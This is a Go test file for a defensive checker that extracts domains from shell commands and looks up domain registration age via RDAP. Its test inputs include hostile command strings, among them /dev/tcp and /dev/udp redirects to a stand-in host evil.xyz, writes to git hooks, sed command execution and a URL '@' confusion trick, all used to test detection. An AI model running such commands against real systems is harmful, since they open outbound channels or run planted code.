package domainage

import (
	"context"
	"net/http"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestExtractDomainsFromCommand_should_StaySilent_When_ARedirectTargetIsAnOrdinaryVariable(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`echo x > $OUT`, `echo x > ${LOG}`, `cat > "$OUT" <<EOF` + "\nhi\nEOF", `echo x >> $TMPDIR/x.log`, `ls 2> "$ERRS"`,
		`for ((i=0;i<3;i++)); do echo $i; done`, `echo ${X:-d}`, `(( n++ ))`, `echo $((1+2))`,
		`sed -n '1,5p' f`, `sed -i 's/a/b/' f`, `jq . f.json`, `sleep 1 && chmod +x run.sh`, `export A=b && ls`,
		`git rebase main`, `git stash`, `git rev-parse HEAD`, `git merge topic`, `git restore f`, `git tag v1`, `git worktree list`,
	} {
		assert.Empty(t, ExtractDomainsFromCommand(command), command)
	}
}

func TestExtractDomainsFromCommand_should_Ask_When_ARedirectCouldReachDev(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`echo x > /dev/$p/evil.xyz/80`, `echo x > $d/tcp/evil.xyz/80`, `echo x > ${d}/udp/evil.xyz/53`,
		`d=/dev/tcp; echo x > $d/evil.xyz/80`, `d=/dev; echo x > $d/tcp/evil.xyz/80`,
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), Unverified, command)
	}
}

func TestExtractDomainsFromCommand_should_Ask_When_AProgramPathOrTargetCanRunRepoCode(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`./ls`, `./deploy.sh`, `bin/cat x`, `/tmp/cat x`, `../ls`,
		`echo x > .git/hooks/pre-commit`, `cp x .git/hooks/pre-commit`, `mv x ./.git/config`, `cp x foo_test.go`, `echo x > a/b_test.go`,
		`sed -e 's/a/b/e' f`, `sed 'e id' f`, `sed $x f`,
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), Unverified, command)
	}
	for _, command := range []string{`/bin/ls`, `/usr/bin/cat x`, `/usr/local/bin/rg foo`, `cp a b`, `mv a b`} {
		assert.Empty(t, ExtractDomainsFromCommand(command), command)
	}
}

func TestExtractDomainsFromCommand_should_ReadBothSidesOfABackslashBeforeAnAt(t *testing.T) {
	t.Parallel()
	for _, command := range []string{`curl 'http://evil.xyz\@github.com/'`, `curl 'http://github.com\@evil.xyz/'`} {
		got := ExtractDomainsFromCommand(command)
		assert.Contains(t, got, "evil.xyz", command)
		assert.Contains(t, got, "github.com", command)
	}
}

func TestIsNewlyRegistered_should_LookAgain_When_TheFailureWindowHasPassed(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(func() (*http.Response, error) { return status(500) })
	now := time.Now()
	d.now = func() time.Time { return now }
	_, err := d.IsNewlyRegistered(context.Background(), "f.xyz")
	require.Error(t, err)
	now = now.Add(30 * time.Second)
	_, _ = d.IsNewlyRegistered(context.Background(), "f.xyz")
	assert.EqualValues(t, 1, calls.Load(), "inside the window the failure is remembered")
	now = now.Add(31 * time.Second)
	_, _ = d.IsNewlyRegistered(context.Background(), "f.xyz")
	assert.EqualValues(t, 2, calls.Load(), "after 61s the lookup is made again")
}

func TestIsNewlyRegistered_should_BoundTheRDAPBody(t *testing.T) {
	t.Parallel()
	padding := strings.Repeat(" ", 2<<20)
	d, _ := countingChecker(func() (*http.Response, error) {
		return body(200, `{"events":[`+padding+`{"eventAction":"registration","eventDate":"2000-01-01T00:00:00Z"}]}`)
	})
	_, err := d.IsNewlyRegistered(context.Background(), "big.xyz")
	assert.Error(t, err)
}

// rdap.org answers 404 both for a name it has no record of and for a TLD with no RDAP
// service. The IANA bootstrap list tells them apart.
func bootstrapChecker(served string, calls *atomic.Int32, bootstrapCalls *atomic.Int32) *DomainAgeChecker {
	d := NewDomainAgeChecker(true)
	d.SetTransport(rdapFunc(func(r *http.Request) (*http.Response, error) {
		if strings.Contains(r.URL.Host, "iana.org") {
			bootstrapCalls.Add(1)
			return body(200, `{"services":[[["`+served+`"],["https://rdap.example/"]]]}`)
		}
		calls.Add(1)
		return status(404)
	}))
	return d
}

func TestIsNewlyRegistered_should_RememberAnUnservedTLDForHours_When_RDAPAnswers404(t *testing.T) {
	t.Parallel()
	var calls, bootstrapCalls atomic.Int32
	d := bootstrapChecker("xyz", &calls, &bootstrapCalls)
	now := time.Now()
	d.now = func() time.Time { return now }

	for range 3 {
		_, err := d.IsNewlyRegistered(context.Background(), "example.ru")
		require.Error(t, err)
	}
	assert.EqualValues(t, 1, calls.Load(), "an unserved TLD is asked about once")
	now = now.Add(2 * time.Hour)
	_, err := d.IsNewlyRegistered(context.Background(), "example.ru")
	require.Error(t, err)
	assert.EqualValues(t, 1, calls.Load(), "and remembered for hours")
	assert.EqualValues(t, 1, bootstrapCalls.Load())
}

func TestIsNewlyRegistered_should_RetryAfterTheShortWindow_When_ATLDIsServedButHasNoRecord(t *testing.T) {
	t.Parallel()
	var calls, bootstrapCalls atomic.Int32
	d := bootstrapChecker("xyz", &calls, &bootstrapCalls)
	now := time.Now()
	d.now = func() time.Time { return now }

	_, err := d.IsNewlyRegistered(context.Background(), "gone.xyz")
	require.Error(t, err)
	now = now.Add(61 * time.Second)
	_, err = d.IsNewlyRegistered(context.Background(), "gone.xyz")
	require.Error(t, err)
	assert.EqualValues(t, 2, calls.Load())
}

func TestIsNewlyRegistered_should_TreatTheTLDAsServed_When_TheBootstrapListCannotBeRead(t *testing.T) {
	t.Parallel()
	var calls atomic.Int32
	d := NewDomainAgeChecker(true)
	d.SetTransport(rdapFunc(func(r *http.Request) (*http.Response, error) {
		if strings.Contains(r.URL.Host, "iana.org") {
			return status(500)
		}
		calls.Add(1)
		return status(404)
	}))
	now := time.Now()
	d.now = func() time.Time { return now }
	_, _ = d.IsNewlyRegistered(context.Background(), "example.ru")
	now = now.Add(61 * time.Second)
	_, _ = d.IsNewlyRegistered(context.Background(), "example.ru")
	assert.EqualValues(t, 2, calls.Load())
}

func TestIsNewlyRegistered_should_SkipTheLookup_When_AReleaseHostIsNamed(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(established)
	for _, command := range []string{
		`curl -L https://objects.githubusercontent.com/x`, `curl https://release-assets.githubusercontent.com/y`,
	} {
		for _, domain := range ExtractDomainsFromCommand(command) {
			_, err := d.IsNewlyRegistered(context.Background(), domain)
			assert.NoError(t, err, command)
		}
	}
	assert.Zero(t, calls.Load())
	_, err := d.IsNewlyRegistered(context.Background(), "bucket.s3.amazonaws.com")
	assert.Error(t, err, "a bucket name is registered by whoever claims it")
}
